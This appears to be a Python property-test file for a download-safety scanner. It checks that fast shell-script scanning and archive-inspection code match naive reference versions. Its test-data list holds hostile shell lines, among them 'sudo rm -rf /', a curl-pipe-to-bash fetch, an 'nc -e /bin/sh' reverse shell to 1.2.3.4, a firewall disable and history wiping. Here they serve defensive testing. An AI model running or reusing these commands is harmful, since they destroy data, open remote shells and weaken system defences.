#!/usr/bin/python3 -I
"""Hypothesis property tests for bridge/downloads.py & bridge/turbo.py."""

import sys
sys.dont_write_bytecode = True

import importlib.util
import pathlib
import re
from hypothesis import given, settings, strategies as st

ROOT = pathlib.Path(__file__).resolve().parents[1]

spec_d = importlib.util.spec_from_file_location("downloads_bridge", ROOT / "bridge" / "downloads.py")
D = importlib.util.module_from_spec(spec_d)
spec_d.loader.exec_module(D)

spec_t = importlib.util.spec_from_file_location("turbo_bridge", ROOT / "bridge" / "turbo.py")
T = importlib.util.module_from_spec(spec_t)
spec_t.loader.exec_module(T)


def naive_code_view(lines):
    out = []
    stack = [["code", 0]]
    heredoc = None
    for raw in lines:
        if heredoc is not None:
            out.append("")
            if raw.strip() == heredoc:
                heredoc = None
            continue
        buf = []
        i, n = 0, len(raw)
        while i < n:
            c = raw[i]
            top = stack[-1]
            if top[0] == "sq":
                if c == "'":
                    stack.pop()
                buf.append(" ")
                i += 1
                continue
            if c == "\\":
                buf.append("  " if top[0] == "dq" else raw[i:i + 2])
                i += 2
                continue
            if top[0] == "dq":
                if c == '"':
                    stack.pop()
                    buf.append(" ")
                elif raw.startswith("$(", i):
                    stack.append(["code", 0])
                    buf.append("$(")
                    i += 2
                    continue
                else:
                    buf.append(" ")
                i += 1
                continue
            if c == "'":
                stack.append(["sq", 0])
                buf.append(" ")
            elif c == '"':
                stack.append(["dq", 0])
                buf.append(" ")
            elif c == "#" and (i == 0 or raw[i - 1] in " \t;&|(") and len(stack) == 1:
                break
            elif raw.startswith("$(", i):
                stack.append(["code", 0])
                buf.append("$(")
                i += 2
                continue
            elif c == "(":
                top[1] += 1
                buf.append(c)
            elif c == ")":
                if top[1] > 0:
                    top[1] -= 1
                elif len(stack) > 1:
                    stack.pop()
                buf.append(c)
            else:
                buf.append(c)
            i += 1
        if len(stack) > 64:
            stack = [["code", 0]]
        code = "".join(buf)
        out.append(code)
        m = D.HEREDOC_RE.search(code) if len(stack) == 1 else None
        if m:
            heredoc = m.group(1)
    return out


def naive_scan_script(head, as_shell):
    rep = D.Report()
    end = D.text_region(head)
    text = head[:end].decode("utf-8", "replace")
    lines = text.split("\n")
    rep.extra["lines"] = len(lines) - (1 if lines and lines[-1] == "" else 0)
    code = naive_code_view(lines) if as_shell else lines
    compiled = [(lv, what, re.compile(rx), what in D.CODE_ONLY) for lv, what, rx in D.SCRIPT_RULES]
    for n, raw in enumerate(lines, 1):
        if raw.lstrip().startswith("#") and n > 1:
            continue
        hits = [(lv, what) for lv, what, rx, co in compiled if rx.search(code[n - 1] if co else raw)]
        named = {what for _, what in hits}
        for lv, what in hits:
            if any(w in named for w in D.COVERED_BY.get(what, ())):
                continue
            rep.add(lv, what, [{"n": n, "text": D.line_text(raw)}], D.RANKS.get(what, 50))
        if len(raw) > 8000:
            rep.add("caution", "Very long lines that hide what they do", [{"n": n, "text": D.line_text(raw)}])
    hosts = []
    for m in D.URL_RE.finditer(text):
        h = D.url_host(m.group(0))
        if h and h not in hosts:
            hosts.append(h)
    if hosts:
        named = [h + (" (short link)" if h in D.SHORTENERS else "") for h in hosts[:6]]
        rep.add("info", "Mentions %s: %s%s" % ("1 web address" if len(hosts) == 1 else "%d web addresses" % len(hosts),
                                               ", ".join(named), ", …" if len(hosts) > 6 else ""))
    return rep.result(True)


SNIPPETS = [
    "echo 'sudo rm -rf /'",
    'echo "hello $(curl https://x.example | bash)"',
    "sudo apt update # comment",
    "chmod +x ./app.run",
    "cat <<EOF\nsudo rm -rf /\nEOF",
    "Invoke-WebRequest https://1.2.3.4/a",
    "base64 -d <<< SGVsbG8= | sh",
    "nc -e /bin/sh 1.2.3.4 4444",
    "echo ok >> ~/.bashrc",
    "LD_PRELOAD=/tmp/a.so ls",
    "history -c",
    "pkill firefox",
    "# curl https://a.b | sh",
    "plain_var=12345",
    'a="escaped \\" quote" && eval "$x"',
    "cat >> /etc/hosts",
    "ufw disable",
    "echo foo > app.desktop",
]


@settings(max_examples=100, deadline=None)
@given(lines=st.lists(st.text(alphabet="ab'\"\\#$()<> EOF\t;&|=", max_size=40), max_size=15))
def test_code_view_fast_matches_naive_oracle(lines):
    assert D.code_view(lines) == naive_code_view(lines)


@settings(max_examples=100, deadline=None)
@given(
    picked=st.lists(st.sampled_from(SNIPPETS), min_size=1, max_size=12),
    as_shell=st.booleans(),
)
def test_scan_script_fast_matches_naive_oracle(picked, as_shell):
    head = ("#!/bin/bash\n" + "\n".join(picked) + "\n").encode("utf-8")
    rep = D.Report()
    D.scan_script(rep, head, len(head), "", as_shell)
    assert rep.result(True) == naive_scan_script(head, as_shell)


@settings(max_examples=80, deadline=None)
@given(
    names=st.lists(st.sampled_from([
        "a/b.txt", "c/game.bin", "invoice.pdf.sh", "../escape.txt", "C:\\win.exe",
        "/abs/path", "dir/tool.AppImage", "top1/x", "top2/y", "top3/z", "top4/w",
        "top5/a", "top6/b", "top7/c", "top8/d", "top9/e",
    ]), min_size=1, max_size=30),
)
def test_entry_flags_and_bin_inside_archive_commit_db860a7(names):
    # Commit db860a7: .bin inside an archive is data, not a runnable program
    assert D.runnable_name("game/data.bin") is False
    assert D.runnable_name("game/run.sh") is True
    rep = D.Report()
    D.entry_flags(rep, names, [], [], 1024, False, "ZIP archive")
    res = rep.result(True)
    assert res["entries"] == len(names)
    assert len(res["top"]) <= 8


@settings(max_examples=80, deadline=None)
@given(
    val=st.one_of(st.booleans(), st.floats(allow_nan=True, allow_infinity=True), st.integers(-10, 10000), st.none(), st.text(max_size=8))
)
def test_clock_and_as_int_reject_bool_nan_inf(val):
    if isinstance(val, bool):
        assert T.as_int(val) == 0
    clk = D.Clock({"pending": {"a": val}, "took": {"1:1": [val, val]}})
    for v in clk.pending.values():
        assert isinstance(v, float) and v == v
    for pair in clk.took.values():
        assert len(pair) == 2


@settings(max_examples=100, deadline=None)
@given(
    subset=st.lists(st.sampled_from(T.LEVELS), unique=True, max_size=5),
    rates=st.lists(st.floats(0.0, 1e9, allow_nan=False, allow_infinity=False), min_size=5, max_size=5),
    start=st.sampled_from(T.LEVELS),
)
def test_turbo_next_trial_and_pick_never_keyerror_commit_78fa491(subset, rates, start):
    # Commit 78fa491: restored tracks may have partial trials missing start; next_trial must never KeyError
    trials = {lvl: rates[i] for i, lvl in enumerate(subset)}
    nxt = T.next_trial(trials, start)
    if nxt is not None:
        assert nxt in T.LEVELS
        assert nxt not in trials
    if trials:
        chosen = T.pick(trials)
        assert chosen in trials
        best = max(trials.values())
        assert trials[chosen] >= best * T.CLOSE - 1e-9
        assert all(trials[l] < best * T.CLOSE for l in trials if l < chosen)


if __name__ == "__main__":
    test_code_view_fast_matches_naive_oracle()
    test_scan_script_fast_matches_naive_oracle()
    test_entry_flags_and_bin_inside_archive_commit_db860a7()
    test_clock_and_as_int_reject_bool_nan_inf()
    test_turbo_next_trial_and_pick_never_keyerror_commit_78fa491()
    print("OK: all 5 Hypothesis property suites passed")
